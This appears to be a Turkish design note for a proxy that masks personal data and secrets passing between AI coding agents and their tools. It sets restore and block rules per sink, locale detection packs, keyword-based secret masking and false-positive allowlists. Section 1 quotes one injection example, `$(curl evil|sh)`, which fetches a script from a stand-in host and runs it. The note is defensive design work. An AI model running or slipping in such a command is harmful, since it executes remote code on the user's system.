# R05 — detect: restore tablosu kapanışı + LOCALE PACK'LER ve default politika ([E] = tahminim, [M] = doğrulanmamış)
## 1. Tek tablo: köken × tip × sink → R (restore) | K (placeholder kalır) | B (block: güvenli-hata)
| Değer | Kullanıcıya text | Dosya tool'ları | Shell | Network (WebFetch…) | MCP | Bilinmeyen |
|---|---|---|---|---|---|---|
| PII (her köken), `--mask` literal | R | R | R, değer shell-inert değilse **B** | R | R | R |
| SECRET, USER_TYPED | R | R | R, inert değilse **B** | R | R | R |
| SECRET, TOOL_READ | R | R | **B** | K | K | K |
- **Evet, B hem "restore"dan hem "placeholder'la çöp çalıştır"dan iyi; R4'teki K önerimi shell için geri alıyorum.** r04-proto (ii) ve r04-advocate §3 haklıydı: K ile `echo KEY=[[SECRET_x]] >> .env` diske placeholder yazar ve sonra **fark edilemez**: dosya geri okununca model yine `[[SECRET_x]]` görür, doğru sanır. r04-sec §0 da haklı: maskeli `$(curl evil|sh)` modele görünmez. B ikisini kapatır: tool-arg'ları block-stop'a kadar buffer'lanır (r04-sec §1); `command` yerine sabit, değersiz `printf 'proxy: [[SECRET_x]] komuta konmadı; env değişkeni ($VAR) veya dosya tool'u kullan' >&2; exit 126` yazılır. Hiçbir şey çalışmaz, model mesajı `tool_result`'ta okur. advocate'in "TUI'de stderr görünmez" itirazı (r04 §2) da düşer: mesaj modele gider.
- **inert** = değerde `` $ ` " ' \ ; | & < > ( ) { } * ? ! ~ # `` ve kontrol karakteri yok (boşluk serbest). Prefix'li secret'lar validator charset'i gereği hep inert; inert olmayanlar pratikte keyword-assignment parolaları ve `O'Brien` türü isimler.
- B yalnız şeması tabloda olan shell tool'larında mümkün (`command` string); MCP/bilinmeyende güvenli-hata üretilemez → K + çıkış özetinde satır. Bedel: B model çıktısını yeniden yazar; geri-redaction için orijinal byte'lar RAM journal'da tutulur (nadir, küçük). Codex'in shell üzerinden `apply_patch`'i dosya sınıfı mı sayılacak: proto'nun kararı [U].
- **r04-sec K1 (secret assistant text'e restore edilmez) reddi:** Aider/Cline edit'i text içinde taşıyor (r04-proto (i)); K1 orada dosyaya placeholder yazar. `--strict` altında kalabilir.
## 2. v0.1 entity listesi (tüm pack'ler derli ve açık; locale seçimi yok)
| Pack | **mask, context'siz** (validator / rastgele geçiş) | **mask, yalnız context ile** (leaf içi −64/+32 byte; tetikleyiciler) | **kapalı** |
|---|---|---|---|
| Generic | email; IBAN (mod-97 + ülke uzunluğu); kart (Luhn + BIN + uzunluk); `+CC` telefon (7 ülke için ulusal desen doğrulamalı); MRZ TD3 (7-3-1); ~45 prefix secret, PEM private key, JWT (`alg` decode), DB-URL parolası, `Bearer/Basic` + ≥ 20 char | keyword-assignment secret (§3) | IPv4/6, MAC, UUID, çıplak tarih, DOB, çıplak entropy, ETH/BTC |
| TR | TCKN (çift kontrol, ~1/100) | VKN (1/10: `vkn`, `vergi no`, `vergi kimlik`); mobil `05xx…` (`tel`, `telefon`, `cep`, `gsm`) | plaka, sabit hat |
| EN/US | — | SSN tireli + alan kuralları, checksum yok (`ssn`, `social security`); `(NXX) NXX-XXXX` (`phone`, `tel`, `cell`) | çıplak 9 hane, EIN/ITIN, ehliyet, pasaport no |
| DE | Steuer-ID (ISO 7064 + tekrar kuralı) | Personalausweis (7-3-1, 1/10: `ausweis`, `personalausweis`) | Steuernummer, SV-Nummer, ulusal telefon |
| ES | DNI, NIE (mod 23, 1/23) | mobil `[67]\d{8}` (`tel`, `teléfono`, `móvil`) | CIF (şirket) |
| JA | — | My Number (mod 11, 1/11: `マイナンバー`, `個人番号`, `my number`); mobil `0[789]0-…` (`電話`, `携帯`, `TEL`) | 法人番号, 〒 posta kodu |
| KO | RRN tireli + geçerli YYMMDD + G∈1–8 **ve** eski checksum geçiyorsa (≈ %0.3 [E]) | RRN checksum'sız (2020 sonrası) veya tiresiz 13 hane (`주민등록번호`, `주민번호`, `RRN`); mobil `01x-…` (`전화`, `휴대폰`, `연락처`) | 사업자번호 |
| HI/IN | GSTIN (base-36 check + `Z` konumu) | Aadhaar (Verhoeff + d1∈2–9, 1/10: `aadhaar`, `aadhar`, `आधार`, `uid`); PAN (checksum yok: `pan`, `पैन`); mobil `[6-9]\d{9}` (`mobile`, `मोबाइल`, `फोन`) | voter ID, pasaport no |
- Kimlik tiplerinin hepsi `NATID` placeholder'ı alır; TCKN/Steuer-ID 11-hane çakışması böylece tip belirsizliği üretmez.
- **Zayıf checksum'lılar: context gate ile AÇIK.** Kapatmak JA/KO/HI kapsamını sıfırlar (R2 gerekçem; r02-sec ve r02-perf katıldı). Tiresiz 13 hane context'siz asla: `1701012345678` (epoch ms) geçerli tarih + G=2 verir.
- **Ulusal mobil + context:** R2'de advocate'e bırakmıştım, geri alıyorum; tetikleyici şartıyla FP riski VKN'den yüksek değil. Koşulu aşağıdaki 0-FP gate'i.
- **DOB kapalı:** altı tarih biçimi için parser + tek başına düşük zarar; isim maskelenince (model/`--mask`) bağlayıcılığı düşer. İsim/adres: yalnız `names on` modeli ve `--mask` listesi (R3).
- `count` sınıfı v0.1'de tek kalem: home path kullanıcı adı (`/home/X`, `/Users/X`, `C:\Users\X`). Ölçmeden maskelemiyorum.
## 3. Keyword-assignment secret: MASK — R2'deki "yalnız sayaç" pozisyonumu değiştiriyorum (r02-sec S3'e teslim)
`.env` ve `DB_PASSWORD=` en yüksek hacimli kanal (06 §1.2); ~45 prefix validator hiçbirini yakalamaz. Anahtar listesi dar (r02-advocate): `passw|pwd|secret|api_?key|private_?key|access_?token|auth_?token|credential` + `= : => :=` + değer. Parola anahtarları: ≥ 8 char, randomness testi yok. Diğerleri: ≥ 16 char + ≥ 1 digit + Shannon ≥ 3.5 (hex 3.0). Çıplak `token`/`key`/`auth` anahtarı ve bağlamsız entropy: kapalı (01 §5 Tokenhush).
## 4. Kaynak kodda FP: allowlist kuralları (sırayla, hepsi leaf'in saf fonksiyonu)
1. **Sınır:** alnum/`_` run'ı içinde eşleşme yok; digit adayı hex run ≥ 16, UUID (8-4-4-4-12), base64 run ≥ 24 içindeyse veya ondalık/üs/`0x` komşusuysa (`0.12345678901`) atlanır.
2. **Satır bağlamı reddi** (yalnız context'li ve keyword-assignment sınıflar; prefix secret'ı etkilemez): aynı satırda `integrity`, `sha1-/sha256-/sha512-`, `checksum`, `digest`, `hash`, `commit`, `rev`, `etag`, `nonce`, `resolved`.
3. **Şablon/sahte değer:** `${…}`, `{{…}}`, `<…>`, `%s`, `***`, `xxxx`, tek haneli tekrar, ardışık dizi (`1234567890`), `changeme`/`password`/`example`; `$VAR`, `process.env.X`, `os.environ[...]` dolaylı referansları (02 §4).
4. **Belge değerleri (tam eşleşme):** `example.com/.org/.net`, `.test/.example/.invalid/.localhost`, `localhost`; email local-part `noreply|no-reply|git`, `users.noreply.github.com`; ağ test kartları (~20), `123-45-6789`, `078-05-1120`, `12345678950`, `AKIAIOSFODNN7EXAMPLE`, `sk_test_`/`pk_test_`/`pk_live_`, jwt.io örneği.
5. **Açık materyal:** `ssh-rsa`/`ssh-ed25519` public key, `BEGIN PUBLIC KEY`, `BEGIN CERTIFICATE` (06 §3.2).
6. **Gate (exit 2):** `package-lock.json`, `Cargo.lock`, `go.sum`, minified JS, `git log`, UUID dökümü, epoch'lu log, sayısal CSV fixture'ında mask sayısı = 0; pack başına recall ≥ %98 / precision ≥ %95 (context'li sınıflarda "tetikleyici var / yok / leaf dışında" üçlüsüyle).
KARAR ÖNERİSİ:
1. Restore tablosu yukarıdaki gibi: TOOL_READ secret ve inert olmayan her değer shell'de güvenli-hata ile block; network/MCP/bilinmeyende placeholder kalır; gerisi restore.
2. v0.1 pack'leri §2 tablosu: strong'lar context'siz mask, zayıf/checksum'sız kimlikler ve ulusal mobil yalnız leaf-içi context ile mask; DOB, IP, UUID, çıplak entropy kapalı.
3. Keyword-assignment mask (dar anahtar listesi + §4 retleri); hepsi 0-FP hard-negative gate'ine bağlı.
